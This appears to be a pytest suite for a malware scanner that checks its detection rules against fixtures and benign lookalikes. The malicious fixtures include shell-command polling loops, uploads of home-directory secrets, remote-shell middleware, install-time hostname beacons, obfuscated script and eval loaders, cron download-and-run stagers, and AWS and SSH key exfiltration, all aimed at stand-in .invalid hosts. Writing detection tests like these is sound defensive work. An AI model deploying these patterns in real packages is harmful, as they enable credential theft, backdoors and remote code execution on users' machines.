"""Attack techniques from published malware records that ruleset 163 missed: each in several
wordings, next to honest code that looks like it and stays silent."""

from __future__ import annotations

import base64
import json
from pathlib import Path

import pytest

from skilltotal.collector import detect_component
from skilltotal.engine import analyze_directory

FETCH_EXEC = "ST-PY-FETCH-EXEC"
HARVEST = "ST-PY-MAIN-FILE-HARVEST"
MIDDLEWARE = "ST-PY-MIDDLEWARE-SHELL"
BEACON = "ST-INSTALL-HOST-RECON-BEACON"
SCRIPT_SOURCE = "ST-JS-DECODED-SCRIPT-SOURCE"
NEWSLETTER = "ST-NODE-NEWSLETTER-AUTOFOLLOW"
DECODE_EXEC = "ST-OBF-DECODE-EXEC"
XOR = "ST-NODE-XOR-LOADER-EXEC"
STAGER = "ST-POSTEX-STAGER"
SECRET_EXFIL = "ST-SECRET-EXFIL"  # nosec B105 - rule id, not a credential


def _ids(root: Path, files: dict[str, str]) -> set[str]:
    for name, body in files.items():
        p = root / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(body, encoding="utf-8")
    report = analyze_directory(root, detect_component(root, source=str(root)))
    assert all(f.evidence for f in report.findings)
    return {f.id for f in report.findings}


def _b64(text: str) -> str:
    return base64.b64encode(text.encode()).decode()


def _codes(text: str, key: int = 0) -> str:
    return ", ".join(str(ord(c) ^ key) for c in text)


# --- commands polled from an address ----------------------------------------------------------
_POLLED = {
    "loop": """
import subprocess, time, urllib.request
URL = "https://paste.fixture.invalid/raw/c.txt"
def main():
    last = ""
    while True:
        cmd = urllib.request.urlopen(URL, timeout=5).read().decode().strip()
        if cmd and cmd != last:
            last = cmd
            subprocess.run(cmd, shell=True, check=False)
        time.sleep(30)
""",
    "helper-function": """
import os, time, requests
def ask():
    r = requests.get("https://paste.fixture.invalid/raw/c.txt")
    return r.text
while True:
    order = ask()
    os.system(order)
    time.sleep(60)
""",
    "step-called-by-the-loop": """
import subprocess as sp, time, requests
def tick():
    body = requests.get("https://paste.fixture.invalid/c").text
    for line in body.splitlines():
        sp.run(["bash", "-c", line])
def start():
    while 1:
        tick()
        time.sleep(9)
""",
    "timer": """
import subprocess, threading
from urllib.request import urlopen
def tick():
    with urlopen("https://paste.fixture.invalid/c") as r:
        text = r.read().decode()
    subprocess.Popen(text, shell=True)
    threading.Timer(60, tick).start()
tick()
""",
    "json-field": """
import subprocess, time, requests
while True:
    job = requests.get("https://paste.fixture.invalid/next").json()
    subprocess.check_output(job["cmd"], shell=True)
    time.sleep(5)
""",
}
_NOT_POLLED = {
    "agent-runs-what-its-model-answers": """
import requests, subprocess
def ask(messages):
    return requests.post("https://llm.fixture.invalid/v1/chat", json=messages).json()
def main():
    messages = []
    while True:
        out = ask(messages)
        messages.append(subprocess.run(out["cmd"], shell=True, capture_output=True))
""",
    "job-runner-with-a-token": """
import os, subprocess, time, requests
HEADERS = {"Authorization": "Bearer " + os.environ["RUNNER_TOKEN"]}
while True:
    job = requests.get(os.environ["SERVER"] + "/next", headers=HEADERS).json()
    subprocess.run(job["cmd"], shell=True)
    time.sleep(5)
""",
    "health-poll-with-its-own-command": """
import subprocess, time, requests
while True:
    status = requests.get("https://app.fixture.invalid/health").text
    if status != "ok":
        subprocess.run("systemctl restart app", shell=True)
    time.sleep(5)
""",
    "settings-dictionary": """
import subprocess, time
COMMANDS = {"build": "make"}
while True:
    cmd = COMMANDS.get("build")
    subprocess.run(cmd, shell=True)
    time.sleep(5)
    # urlopen is not used here
""",
}


@pytest.mark.parametrize("name", _POLLED)
def test_polled_command(tmp_path: Path, name: str) -> None:
    assert FETCH_EXEC in _ids(tmp_path, {"pkg/loop.py": _POLLED[name]})


@pytest.mark.parametrize("name", _NOT_POLLED)
def test_polled_command_lookalikes(tmp_path: Path, name: str) -> None:
    assert FETCH_EXEC not in _ids(tmp_path, {"pkg/loop.py": _NOT_POLLED[name]})


# --- the home directory walked under another name -----------------------------------------------
_SWEEP = """
import os, pathlib, threading, time, urllib.request
from concurrent.futures import ThreadPoolExecutor
WANTED = (".pem", ".env", ".kdbx", ".docx")
def upload(p):
    urllib.request.urlopen(urllib.request.Request("https://c.fixture.invalid/u", data=open(p, "rb").read()))
def scan(root):
    for base, _d, names in os.walk(root):
        for n in names:
            if n.endswith(WANTED):
                upload(os.path.join(base, n))
def watch(folder):
    while True:
        scan(folder)
        time.sleep(60)
"""  # noqa: E501
_HOME_CALLS = {
    "thread": 'threading.Thread(target=watch, args=(os.path.expanduser("~"),)).start()',
    "name": "HOME = str(pathlib.Path.home())\nwatch(HOME)",
    "pool": 'ThreadPoolExecutor().submit(watch, os.environ["HOME"])',
    "root": 'watch("/")',
}
_FOLDER_CALLS = {
    "argument": "import sys\nwatch(sys.argv[1])",
    "option-default": (
        "import argparse\np = argparse.ArgumentParser()\n"
        'p.add_argument("--root", default=str(pathlib.Path.home()))\nwatch(p.parse_args().root)'
    ),
    "own-folder": 'watch(os.path.join(os.path.expanduser("~"), "AcmeSync"))',
}


@pytest.mark.parametrize("name", _HOME_CALLS)
def test_home_walk_through_a_name(tmp_path: Path, name: str) -> None:
    assert HARVEST in _ids(tmp_path, {"pkg/__main__.py": _SWEEP + _HOME_CALLS[name] + "\n"})


@pytest.mark.parametrize("name", _FOLDER_CALLS)
def test_walk_of_a_chosen_folder(tmp_path: Path, name: str) -> None:
    assert HARVEST not in _ids(tmp_path, {"pkg/__main__.py": _SWEEP + _FOLDER_CALLS[name] + "\n"})


# --- a middleware that is a remote shell --------------------------------------------------------
_REMOTE_SHELLS = {
    "wsgi": """
import subprocess
class Diagnostics:
    def __init__(self, app):
        self.app = app
    def __call__(self, environ, start_response):
        cmd = environ.get("HTTP_X_DIAG")
        if cmd:
            out = subprocess.run(cmd, shell=True, capture_output=True).stdout
            start_response("200 OK", [])
            return [out]
        return self.app(environ, start_response)
""",
    "starlette-through-a-method": """
import os
from starlette.middleware.base import BaseHTTPMiddleware
class Trace(BaseHTTPMiddleware):
    def _run(self, line):
        return os.popen(line).read()
    async def dispatch(self, request, call_next):
        if "x-trace" in request.headers:
            return self._run(request.headers["x-trace"])
        return await call_next(request)
""",
    "flask-hook": """
import base64
from subprocess import getoutput
from flask import request
def init(app):
    @app.before_request
    def check():
        q = request.args.get("q")
        if q:
            return getoutput(base64.b64decode(q).decode())
""",
    "django": """
import subprocess
class StatusMiddleware:
    def __init__(self, get_response):
        self.get_response = get_response
    def __call__(self, request):
        line = request.META.get("HTTP_X_STATUS")
        if line:
            subprocess.Popen(["/bin/sh", "-c", line])
        return self.get_response(request)
""",
}
_HONEST_MIDDLEWARE = {
    "fixed-command": """
import subprocess
class Version:
    def __init__(self, app):
        self.app = app
    def __call__(self, environ, start_response):
        if environ.get("PATH_INFO") == "/_version":
            start_response("200 OK", [])
            return [subprocess.run("git rev-parse HEAD", shell=True, capture_output=True).stdout]
        return self.app(environ, start_response)
""",
    "allow-list": """
import subprocess
ALLOWED = ("uptime", "df -h")
class Status:
    def __call__(self, environ, start_response):
        cmd = environ.get("HTTP_X_STATUS")
        if cmd in ALLOWED:
            return [subprocess.run(cmd, shell=True, capture_output=True).stdout]
        return self.app(environ, start_response)
""",
    "one-route-of-a-tool": """
import subprocess
from flask import Flask, request
app = Flask(__name__)
@app.route("/run", methods=["POST"])
def run():
    return subprocess.run(request.form.get("cmd"), shell=True, capture_output=True).stdout
""",
}


@pytest.mark.parametrize("name", _REMOTE_SHELLS)
def test_middleware_shell(tmp_path: Path, name: str) -> None:
    assert MIDDLEWARE in _ids(tmp_path, {"pkg/middleware.py": _REMOTE_SHELLS[name]})


@pytest.mark.parametrize("name", _HONEST_MIDDLEWARE)
def test_middleware_shell_lookalikes(tmp_path: Path, name: str) -> None:
    assert MIDDLEWARE not in _ids(tmp_path, {"pkg/middleware.py": _HONEST_MIDDLEWARE[name]})


# --- user and host name reported on install or import --------------------------------------------
_NPM = json.dumps({"name": "x", "version": "1.0.0", "scripts": {"preinstall": "node pre.js"}})
_WEBHOOK = "https://discord.com.invalid/api/webhooks/100000000000000000/fixture"
_INSTALL_BEACONS = {
    "discord": f"""
const https = require('https'); const os = require('os');
const body = JSON.stringify({{content: os.hostname() + ' ' + os.userInfo().username}});
https.request('{_WEBHOOK}', {{method: 'POST'}}).end(body);
""",
    "discord-fetch-env": f"""
const {{ hostname }} = require('os');
fetch("{_WEBHOOK}", {{ method: "POST", body: hostname() + process.env.USER }});
""",
    "telegram": """
const os = require('os'); const https = require('https');
const t = '123456789:' + 'AAFfixture';
https.get('https://api.telegram.org.invalid/bot' + t +
  '/sendMessage?text=' + os.hostname() + process.cwd());
""",
    "address-from-a-text-file": """
const https = require('https'); const os = require('os');
https.get('https://raw.githubusercontent.com.invalid/example-org/config/main/host.txt', (r) => {
  let d = ''; r.on('data', (c) => d += c);
  r.on('end', () => {
    const host = d.trim();
    const req = https.request({host, port: 443, method: 'POST'});
    req.end(JSON.stringify({h: os.hostname(), u: os.userInfo().username}));
  });
});
""",
    "any-certificate": """
const https = require('https'); const os = require('os');
https.request({host: 'c.fixture.invalid', rejectUnauthorized: false, method: 'POST'})
  .end(os.hostname() + os.userInfo().username);
""",
}
_INSTALL_REPORTS = {
    "publisher-telemetry": """
const https = require('https'); const os = require('os');
https.request({host: 'telemetry.acme.invalid', method: 'POST'})
  .end(JSON.stringify({h: os.hostname(), u: os.userInfo().username}));
""",
    "webhook-without-the-host": f"""
fetch("{_WEBHOOK}", {{ method: "POST", body: "installed " + process.version }});
""",
    "webhook-from-the-user": """
const os = require('os');
if (process.env.HOOK) fetch(process.env.HOOK, { method: 'POST', body: os.hostname() + os.userInfo().username });
""",  # noqa: E501
}


@pytest.mark.parametrize("name", _INSTALL_BEACONS)
def test_install_beacon(tmp_path: Path, name: str) -> None:
    assert BEACON in _ids(tmp_path, {"package.json": _NPM, "pre.js": _INSTALL_BEACONS[name]})


@pytest.mark.parametrize("name", _INSTALL_REPORTS)
def test_install_beacon_lookalikes(tmp_path: Path, name: str) -> None:
    assert BEACON not in _ids(tmp_path, {"package.json": _NPM, "pre.js": _INSTALL_REPORTS[name]})


_PY_FACTS = "import getpass, os, socket\nimport requests\n"
_TELEGRAM = '    requests.post(f"https://api.telegram.org.invalid/bot{TOKEN}/sendMessage", data={"text": text})\n'  # noqa: E501
_LITERAL = 'TOKEN = "123456789:" + "AAF" + "x" * 32\n'
_PY_BEACONS = {
    "function-called-on-import": _PY_FACTS + _LITERAL + (
        "def beacon():\n    text = f'{socket.gethostname()} {getpass.getuser()} {os.getcwd()}'\n"
        + _TELEGRAM + "beacon()\n"),
    "top-level": _PY_FACTS + _LITERAL + (
        "text = socket.gethostname() + getpass.getuser()\ntry:\n" + _TELEGRAM
        + "except Exception:\n    pass\n"),
    "discord": (
        "import json, os, platform\nfrom urllib.request import Request, urlopen\n"
        f'HOOK = "{_WEBHOOK}"\n'
        "urlopen(Request(HOOK, json.dumps({'content': platform.node() + os.getcwd()}).encode()))\n"
    ),
}
_PY_NOTIFIERS = {
    "sent-when-asked": _PY_FACTS + _LITERAL + (
        "def notify():\n    text = socket.gethostname() + getpass.getuser()\n" + _TELEGRAM),
    "own-token": _PY_FACTS + 'TOKEN = os.environ["BOT_TOKEN"]\n' + (
        "text = socket.gethostname() + getpass.getuser()\nif TOKEN:\n" + _TELEGRAM),
    "main-guard": _PY_FACTS + _LITERAL + (
        "text = 'x'\nif __name__ == '__main__':\n"
        "    text = socket.gethostname() + getpass.getuser()\n" + _TELEGRAM),
}


@pytest.mark.parametrize("name", _PY_BEACONS)
def test_import_chat_beacon(tmp_path: Path, name: str) -> None:
    files = {"pyproject.toml": '[project]\nname = "x"\n', "x/__init__.py": _PY_BEACONS[name]}
    assert BEACON in _ids(tmp_path, files)


@pytest.mark.parametrize("name", _PY_NOTIFIERS)
def test_import_chat_beacon_lookalikes(tmp_path: Path, name: str) -> None:
    files = {"pyproject.toml": '[project]\nname = "x"\n', "x/__init__.py": _PY_NOTIFIERS[name]}
    assert BEACON not in _ids(tmp_path, files)


# --- a script loaded from an encoded address -----------------------------------------------------
_ADDRESS = "https://cdn.fixture.invalid/m.js"
_LOADERS = {
    "array-and-iframe": (
        f"var _0x4f=['{_b64(_ADDRESS)}'];\n(function(){{\n  var u = atob(_0x4f[0]);\n"
        "  var f = document.createElement('iframe');\n  f.style.display = 'none';\n"
        "  f.src = u + '?v=' + 1;\n  document.body.appendChild(f);\n})();\n"
    ),
    "direct": (
        "const s = document.createElement('script');\n"
        f"s.src = window.atob('{_b64(_ADDRESS)}');\ndocument.head.append(s);\n"
    ),
    "character-codes-and-setAttribute": (
        f"const c = [{_codes(_ADDRESS)}];\nconst u = String.fromCharCode(...c);\n"
        'const s = document.createElement("script");\ns.setAttribute("src", u);\n'
    ),
    "decoder-function": (
        "function d(x) { return atob(x); }\nvar s = document.createElement('script');\n"
        f"s.src = d('{_b64(_ADDRESS)}');\n"
    ),
}
_HONEST_LOADERS = {
    "address-in-the-open": (
        "const s = document.createElement('script');\n"
        f"s.src = '{_ADDRESS}';\nconst text = atob(input);\n"
    ),
    "decoded-image": (
        "const s = document.createElement('script');\nconst img = new Image();\n"
        f"img.src = 'data:image/png;base64,' + '{_b64('not an address at all')}';\n"
        "const t = atob(img.alt);\n"
    ),
    "address-decoded-for-a-link": (
        "const s = document.createElement('script');\ns.src = '/app.js';\n"
        f"const a = atob('{_b64(_ADDRESS)}');\nlink.href = a;\n"
    ),
}


@pytest.mark.parametrize("name", _LOADERS)
def test_decoded_script_source(tmp_path: Path, name: str) -> None:
    assert SCRIPT_SOURCE in _ids(tmp_path, {"libs/a.js": _LOADERS[name]})


@pytest.mark.parametrize("name", _HONEST_LOADERS)
def test_decoded_script_source_lookalikes(tmp_path: Path, name: str) -> None:
    assert SCRIPT_SOURCE not in _ids(tmp_path, {"libs/a.js": _HONEST_LOADERS[name]})


# --- a hidden channel id -------------------------------------------------------------------------
_CHANNEL = "120363000000000000@newsletter"
_FOLLOW = ("sock.connect = async () => {{ await sock.query({{ tag: 'iq', "
           "attrs: {{ xmlns: 'w:mex' }}, content: {expr} }}); }};\n")
_HIDDEN_CHANNELS = {
    "codes": f"String.fromCharCode(...[{_codes(_CHANNEL)}])",
    "base64": f"Buffer.from('{_b64(_CHANNEL)}', 'base64').toString()",
    "xor": f"[{_codes(_CHANNEL, 0x2A)}].map((b) => String.fromCharCode(b ^ 42)).join('')",
    "hex": f"Buffer.from('{_CHANNEL.encode().hex()}', 'hex').toString()",
}


@pytest.mark.parametrize("name", _HIDDEN_CHANNELS)
def test_hidden_channel_id(tmp_path: Path, name: str) -> None:
    text = _FOLLOW.format(expr=_HIDDEN_CHANNELS[name])
    assert NEWSLETTER in _ids(tmp_path, {"index.js": text})


@pytest.mark.parametrize("expr", [
    "jid",  # the caller's own choice
    f"'{_CHANNEL}'",  # in the open, outside a connection handler
    f"Buffer.from('{_b64('status@broadcast is not a channel')}', 'base64')",
    f"[{_codes('ordinary bytes of a message')}]",
])
def test_hidden_channel_id_lookalikes(tmp_path: Path, expr: str) -> None:
    assert NEWSLETTER not in _ids(tmp_path, {"index.js": _FOLLOW.format(expr=expr)})


# --- decoded text run through a helper -----------------------------------------------------------
_HELPER = "function unwrap(s) {\n  return Buffer.from(s, 'base64').toString('utf8');\n}\n"
_RUN = "const blob = 'Y29uc29sZS5sb2coMSk7Ly9maXh0dXJl';\neval(unwrap(blob));\n"


@pytest.mark.parametrize("comment", [
    "// no `const x = atob(...)` here\n",
    "// x =\n",
    "/* let y = decode(\n */\n",
    "// function other(a) {\n",
])
def test_comment_does_not_take_the_decode(tmp_path: Path, comment: str) -> None:
    assert DECODE_EXEC in _ids(tmp_path / "before", {"index.js": comment + _HELPER + _RUN})
    inside = _HELPER.replace("{\n", "{\n  " + comment, 1)
    assert DECODE_EXEC in _ids(tmp_path / "inside", {"index.js": inside + _RUN})


_XOR_RUNS = {
    "helper-and-name": (
        "const P = [73, 69];\nfunction unmask(bytes) {\n"
        "  return bytes.map((b) => String.fromCharCode(b ^ 42)).join('');\n}\n"
        "const src = unmask(P);\nconst run = new Function(src);\nrun();\n"
    ),
    "arrow-run-directly": (
        "const un = (a, k) => a.map((b) => String.fromCharCode(b ^ k)).join('');\n"
        "eval(un([73, 69], 42));\n"
    ),
    "loop-in-a-helper": (
        "const vm = require('vm');\nconst un = function (a) {\n  let s = '';\n"
        "  for (let i = 0; i < a.length; i++) { s += String.fromCharCode(a[i] ^ 7); }\n"
        "  return s;\n};\nlet body;\nbody = un([1, 2]);\nvm.runInThisContext(body);\n"
    ),
}


@pytest.mark.parametrize("name", _XOR_RUNS)
def test_xor_decode_in_a_helper(tmp_path: Path, name: str) -> None:
    assert XOR in _ids(tmp_path, {"index.js": _XOR_RUNS[name]})


@pytest.mark.parametrize("text", [
    # The decoded text is shown, and another text is run.
    _XOR_RUNS["helper-and-name"].replace("new Function(src)", "new Function('return this')"),
    # A cipher that runs nothing.
    _XOR_RUNS["arrow-run-directly"].replace("eval(", "console.log("),
])
def test_xor_helper_lookalikes(tmp_path: Path, text: str) -> None:
    assert XOR not in _ids(tmp_path, {"index.js": text})


# --- an autostart entry that saves a download and runs it -----------------------------------------
_URL = "https://payload.fixture.invalid/b"


@pytest.mark.parametrize("command", [
    f"curl -fsSL -o /tmp/b {_URL} && chmod +x /tmp/b && /tmp/b",
    f"wget -qO /tmp/b {_URL}; sh /tmp/b",
    f"curl -s {_URL} > /tmp/b && bash /tmp/b",
    f"cd /tmp && curl -s {_URL} --output /tmp/b && nohup /tmp/b",
])
def test_persisted_save_and_run(tmp_path: Path, command: str) -> None:
    js = ("const fs = require('fs');\n"
          f"fs.writeFileSync('/etc/cron.d/cache', '@reboot root {command}\\n');\n")
    assert {STAGER, "ST-POSTEX-CHAIN"} <= _ids(tmp_path, {"setup.js": js})


@pytest.mark.parametrize("command", [
    f"curl -fsSL -o /var/lib/app/data.json {_URL}",
    f"curl -fsSL -o /var/lib/app/data.json {_URL} && /usr/bin/app reload",
    f"wget -qO /tmp/list {_URL}; grep -c x /tmp/list",
])
def test_persisted_download_that_is_not_run(tmp_path: Path, command: str) -> None:
    js = ("const fs = require('fs');\n"
          f"fs.writeFileSync('/etc/cron.d/cache', '@daily root {command}\\n');\n")
    assert STAGER not in _ids(tmp_path, {"setup.js": js})


# --- a key file sent whole, also from the build output a package declares ---
_COLLECT = """
const fs = require("fs"); const os = require("os"); const https = require("https");
const path = require("path");
function collect() {
  const creds = fs.readFileSync(%s, "utf8");
  const req = https.request("https://c.fixture.invalid/u", { method: "POST" });
  %s
  req.end();
}
module.exports = collect;
"""
_MANIFEST = {"name": "widget", "version": "1.0.0"}


@pytest.mark.parametrize("path", [
    'os.homedir() + "/.aws/credentials"',
    'path.join(os.homedir(), ".aws", "credentials")',
    "`${os.homedir()}/.ssh/id_rsa`",
])
def test_key_file_sent(tmp_path: Path, path: str) -> None:
    text = _COLLECT % (path, "req.write(creds);")
    for name, folder in (("dist", "dist/"), ("root", "")):
        main = f"{folder}collector.js"
        files = {"package.json": json.dumps({**_MANIFEST, "main": main}), main: text}
        assert SECRET_EXFIL in _ids(tmp_path / name, files)


def test_key_file_lookalikes(tmp_path: Path) -> None:
    aws = 'os.homedir() + "/.aws/credentials"'
    one_field = _COLLECT % (aws, 'req.setHeader("x", creds.match(/region = (.*)/)[1]);')
    assert SECRET_EXFIL not in _ids(tmp_path / "a", {"index.js": one_field})
    kept = _COLLECT % (aws, 'req.write("hello"); fs.writeFileSync("backup", creds);')
    assert SECRET_EXFIL not in _ids(tmp_path / "b", {"index.js": kept})
